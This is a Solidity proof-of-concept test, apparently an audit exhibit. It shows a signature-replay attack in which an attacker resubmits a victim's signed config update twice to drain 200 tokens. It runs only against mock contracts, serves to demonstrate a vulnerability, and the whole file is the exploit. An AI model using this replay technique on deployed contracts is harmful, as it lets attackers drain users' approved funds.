// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";

contract Exploit_268_L01_r1 is ExhibitHarness {
    address internal victim;
    address internal attacker;
    bytes32 internal projId;
    bytes32 internal reqId;
    string internal updatedConfig = "updated_config";
    bytes internal sig;

    function exploit() internal override {
        uint256 pk = 0xA11CE;
        victim = vm.addr(pk);
        attacker = vm.addr(0xB0B);

        _victim(victim);
        _attacker(attacker);
        _protocol(address(blueprint));
        _measureToken(address(mockToken));
        _impact("token_decimals", 18);
        _impact("cond_victim_signature", 1);
        _impact("cond_front_run", 1);

        _setupPayment();
        _setupVictim();
        _createDeployment();
        _signUpdate(pk);

        uint256 beforeBal = mockToken.balanceOf(victim);

        vm.startPrank(attacker);
        blueprint.updateWorkerDeploymentConfigWithSig(
            address(mockToken), projId, reqId, updatedConfig, sig
        );
        blueprint.updateWorkerDeploymentConfigWithSig(
            address(mockToken), projId, reqId, updatedConfig, sig
        );
        vm.stopPrank();

        uint256 afterBal = mockToken.balanceOf(victim);
        assertEq(beforeBal - afterBal, 200e18, "replay did not drain victim");
    }

    function _setupPayment() private {
        blueprint.addPaymentAddress(address(mockToken));
        blueprint.setCreateAgentTokenCost(address(mockToken), 0);
        blueprint.setUpdateCreateAgentTokenCost(address(mockToken), 100e18);
    }

    function _setupVictim() private {
        mockToken.mint(victim, 1000e18);
        vm.prank(victim);
        mockToken.approve(address(blueprint), type(uint256).max);
    }

    function _createDeployment() private {
        projId = keccak256("replay-project");
        vm.prank(victim);
        reqId = blueprint.createAgentWithToken(
            projId, "proposal", workerAddress, "server", address(mockToken)
        );
    }

    function _signUpdate(uint256 pk) private {
        bytes32 digest = blueprint.getRequestDeploymentDigest(
            projId, updatedConfig, "app.crestal.network"
        );
        (uint8 v, bytes32 r, bytes32 s) = vm.sign(pk, digest);
        sig = abi.encodePacked(r, s, v);
    }
}
